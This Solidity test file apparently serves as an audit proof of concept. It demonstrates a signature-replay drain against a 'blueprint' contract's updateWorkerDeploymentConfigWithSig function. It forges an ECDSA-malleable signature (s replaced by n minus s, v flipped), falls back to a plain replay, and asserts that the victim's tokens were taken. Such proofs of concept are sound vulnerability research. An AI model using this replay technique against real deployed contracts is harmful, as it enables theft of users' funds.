// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L03_r1 is ExhibitHarness {
    uint256 constant COST = 100e18;
    address victim;
    address attacker;
    address feeWallet;

    function _setupProtocol() internal {
        feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
        victim = vm.addr(0xA11CE);
        attacker = vm.addr(0xBAD);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() internal returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server.crestal.network", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setupProtocol();

        bytes32 reqId = _createDeployment();

        // legit update by victim
        (bytes memory sig, ) = generateSignature(projectId, "cfg1", "app.crestal.network");
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, "cfg1", sig);

        _victim(victim);
        _attacker(attacker);
        _protocol(feeWallet);
        uint256 victimBalBefore = mockToken.balanceOf(victim);

        // attacker replays with malleable signature (v flipped, s' = n - s)
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        uint8 v; bytes32 r; bytes32 s;
        (v, r, s) = _split(sig);
        bytes32 s2 = bytes32(n - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        bytes memory mallSig = abi.encodePacked(r, s2, v2);
        bool okMall = _bypass("malleableReplayUpdate", address(blueprint), "");
        // try malleable; if OZ rejects non-canonical s, plain replay (no dedup exists)
        try Exploit_391_L03_r1(address(this))._replay(address(mockToken), projectId, reqId, "cfg1", mallSig) {
            okMall = true;
        } catch {
            okMall = false;
        }
        if (!okMall) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, "cfg1", sig);
        }

        uint256 victimBalAfter = mockToken.balanceOf(victim);
        assertTrue(victimBalBefore - victimBalAfter >= COST, "no replay drain");
    }

    function _replay(address tok, bytes32 pid, bytes32 rid, string memory cfg, bytes memory sig) external {
        blueprint.updateWorkerDeploymentConfigWithSig(tok, pid, rid, cfg, sig);
    }

    function _split(bytes memory sig) internal pure returns (uint8 v, bytes32 r, bytes32 s) {
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
    }
}
